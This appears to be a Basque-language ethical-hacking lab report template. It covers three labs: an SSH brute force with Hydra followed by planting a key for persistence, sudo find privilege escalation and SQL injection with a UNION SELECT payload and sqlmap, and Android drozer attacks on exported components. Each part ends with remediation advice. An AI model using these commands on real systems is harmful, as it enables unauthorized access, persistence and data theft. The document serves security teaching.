# Hacking Etikoa

## 1. — Sistema konprometituak finkatu eta erabiltzea: Pasahitz bidezko erasoa

Atal honetan, helburuko sistemako autentifikazio-zerbitzu baten aurka burututako pasahitz bidezko erasoa, erabilitako baliabideak, jarraitutako pauso erreplikagarriak eta lortutako sarbidearen finkapena dokumentatzen dira.

### 1.1. Ingurunea eta baliabideak
* **Helburuko makina (IP):** `[192.168.50.10]`
* **Erasotutako zerbitzua eta portua:** SSH (`22/TCP`) / Web Login (`80/TCP`)
* **Erasotzailearen makina:** Kali Linux (`[192.168.74.21]`)
* **Erabilitako tresnak eta baliabideak:** `Hydra` v9.5, `John the Ripper`, `SecLists` / `rockyou.txt` hiztegia.

### 1.2. Erasoa burutzeko pausoak

1. **Erabiltzaile-izenen enumerazioa eta hiztegia prestatzea:**
   Aurretiazko azterketan identifikatutako balizko erabiltzaileekin (`[admin]`, `[erabiltzailea1]`, `[operadorea]`) `users.txt` fitxategia sortu da, eta pasahitz-hiztegi gisa `/usr/share/wordlists/rockyou.txt` erabili da.

2. **Indar gorriko / hiztegi bidezko erasoa exekutatzea (`Hydra`):**
   SSH zerbitzuaren aurka kredentzial baliodunak lortzeko honako komando hau exekutatu da:
   ```bash
   hydra -L users.txt -P /usr/share/wordlists/rockyou.txt -t 4 -vV ssh://[192.168.X.X]
   ```

3. **Lortutako kredentzialak eta etorkizuneko sarbidea bermatzea:**
   Sarbidea egiaztatzeko eta etorkizuneko konexioak bermatzeko, SSH bidez konektatu gara eta gure gako publikoa (`id_rsa.pub`) `~/.ssh/authorized_keys` fitxategian txertatu dugu:
   ```bash
   ssh [erabiltzailea1]@[192.168.X.X]
   mkdir -p ~/.ssh && chmod 700 ~/.ssh
   echo "[ssh-rsa AAAAB3Nza...]" >> ~/.ssh/authorized_keys
   chmod 600 ~/.ssh/authorized_keys
   ```

### 1.4. Konponketa-gomendioak
* **Epe motzera:** Pasahitz ahulak berehala aldatu eta gutxienez 12 karaktereko konplexutasun-politika ezarri.
* **Epe ertainera:** `Fail2Ban` instalatu eta konfiguratu saiakera okerren kopurua mugatzeko, eta SSH zerbitzuan pasahitz bidezko autentifikazioa desgaitu (`PasswordAuthentication no`), gako kriptografikoak soilik onartuz.

---

## 2. Proba-inguruneak eta web-aplikazioak erasotzea

Atal honetan, sistemaren barruan pribilegioak eskalatzeko eta baimendu gabeko datuetara sartzeko ustiatutako ahultasunak zehazten dira.

### 2.1. Baimendu gabeko funtzionaltasunera sarrera (Pribilegioen eskalada)

* **Identifikatutako ahultasuna:** `sudo` baimenen konfigurazio okerra (`NOPASSWD` murrizketarik gabeko bitar batean: `[adib. /usr/bin/find edo /usr/bin/vim]`).
* **Ustiapen-pausoak (erreplikagarriak):**
  1. Sisteman sartu ondoren, uneko erabiltzailearen `sudo` pribilegioak egiaztatu dira:
     ```bash
     sudo -l
     ```
     Irteerak erabiltzaileak pasahitzik gabe (`NOPASSWD`) `root` gisa `[adib. /usr/bin/find]` exekuta dezakeela erakutsi du.
  2. GTFOBins metodologiari jarraituz, bitar horren funtzionaltasuna ustiatu da `root` shell interaktibo bat lortzeko:
     ```bash
     sudo /usr/bin/find . -exec /bin/sh -p \; -quit
     ```
  3. Eskalatutako pribilegioak egiaztatu dira:
     ```bash
     id
     # Irteera: uid=0(root) gid=0(root) groups=0(root)
     ```
* **Ebidentziak:**
  > **[TXERTATU HEMEN 3. IRUDIA]:** *`sudo -l` irteera eta `id` komandoa `uid=0(root)` erakutsiz.*

### 2.2. Baimendu gabeko datuetara sarrera

* **Identifikatutako ahultasuna:** SQL Injection (SQLi) autentifikazio-/bilaketa-parametroan (`[adib. /perfila.php?id=1]`) eta IDOR (Insecure Direct Object Reference) erabiltzaileen profilen kontsultan.
* **Ustiapen-pausoak (erreplikagarriak):**
  1. Web-aplikazioaren eskaerak `Burp Suite` bidez harrapatzean, `[id]` parametroa zuzenean datu-baseko kontsultan txertatzen dela egiaztatu da (karaktere bakarreko komatxoa `'` sartzean SQL sintaxi-errorea itzultzen baitu).
  2. `UNION SELECT` bidezko injekzioa erabili da datu-baseko taulak eta kredentzial konfidentzialak ateratzeko:
     ```http
     GET /perfila.php?id=-1 UNION SELECT 1,username,password,email FROM users-- - HTTP/1.1
     Host: [192.168.X.X]
     ```
  3. Horrez gain, `sqlmap` bidez datu-basearen egitura eta baimendu gabeko erregistroak automatikoki baliozkotu dira:
     ```bash
     sqlmap -u "http://[192.168.10.50]/perfila.php?id=1" --dbs --dump -T users
     ```

### 2.3. Konponketa-gomendioak
* **Pribilegioen eskalada:** `/etc/sudoers` fitxategia berrikusi eta behar-beharrezkoak ez diren `NOPASSWD` baimenak kendu.
* **Datuetara sarrera:** Datu-baseko kontsulta guztietan *Prepared Statements* (kontsulta parametrizatuak) erabili eta saio-token bakoitzak dagokion erabiltzailearen baliabideak soilik atzi ditzakeela egiaztatu zerbitzariaren aldean.

---

## 3. Telefonia mugikorreko aplikazioak aztertzea eta erasotzea

Atal honetan, Android aplikazioaren bezero-aldeko azterketa teknikoa (`adb` eta `drozer` tresnak erabiliz), identifikatutako osagai kalteberak, egindako eraso garbia eta konpontzeko gomendioak aurkezten dira.

### 3.1. Aztertutako aplikazioa eta tresnak
* **Aplikazioaren izena / Paketea:** `[Aplikazioaren Izena]` (`[com.erronka.app]`)
* **Analisi-ingurunea:** Android gailu emulatua / fisikoa + `adb` (Android Debug Bridge) + `drozer` framework-a.

### 3.2. Osagai ahulen identifikazioa (`drozer` eta `adb`)

1. **Gailura konektatzea eta `drozer` saioa abiaraztea:**
   ```bash
   adb devices
   adb forward tcp:31415 tcp:31415
   drozer console connect
   ```

2. **Eraso-azalera (*Attack Surface*) aztertzea:**
   Aplikazioak kanpora esportatutako osagaiak identifikatzean, babesik gabeko Activity-ak eta Content Provider-ak aurkitu dira:
   ```bash
   run app.package.attacksurface [com.erronka.app]
   run app.activity.info -a [com.erronka.app]
   run app.provider.info -a [com.erronka.app]
   ```
   **Identifikatutako osagai kalteberak:**
   * **Exported Activities:** `[com.erronka.app.AdminPanelActivity]` (autentifikaziorik eta baimenik gabe eskuragarri).
   * **Exported Content Providers:** `content://[com.erronka.app.provider]/users` (irakurketa-baimenik eskatu gabe).

### 3.3. Mugikorreko aplikazioaren aurkako erasoa (Ustiapena)

1. **Baimendu gabeko pantailara sartzea (Exported Activity ustiatzea):**
   Autentifikazio-pantaila saihestuz, zuzenean administratzailearen jarduera (`AdminPanelActivity`) abiarazi da `drozer` eta `adb` bidez:
   ```bash
   # drozer bidez:
   run app.activity.start --component [com.erronka.app] [com.erronka.app.AdminPanelActivity]

   # adb bidez (baliokidea):
   adb shell am start -n [com.erronka.app]/[com.erronka.app.AdminPanelActivity]
   ```

2. **Datu sentikorrak ateratzea (Content Provider ustiatzea):**
   Esportatutako Content Provider-ari kontsulta zuzena eginez, erabiltzaileen datu pribatuak irakurri dira baimenik gabe:
   ```bash
   run app.provider.query content://[com.erronka.app.provider]/users --vertical
   ```

### 3.4. Segurtasuna hobetzeko gomendioak
* **`AndroidManifest.xml` gogortzea:** Beste aplikazioek atzitu behar ez dituzten Activity, Service eta Broadcast Receiver guztietan `android:exported="false"` atributua ezarri.
* **Content Provider-ak babestea:** Esportatu beharreko hornitzaileetan `android:permission` (maila: `signature`) ezarri eta SQL injekzioak saihesteko kontsulta parametrizatuak erabili.
* **Datuen biltegiratze segurua:** Ez gorde kredentzialik edo tokenik testu lauan `SharedPreferences` edo SQLite datu-baseetan; erabili `Android Keystore System` eta `EncryptedSharedPreferences`.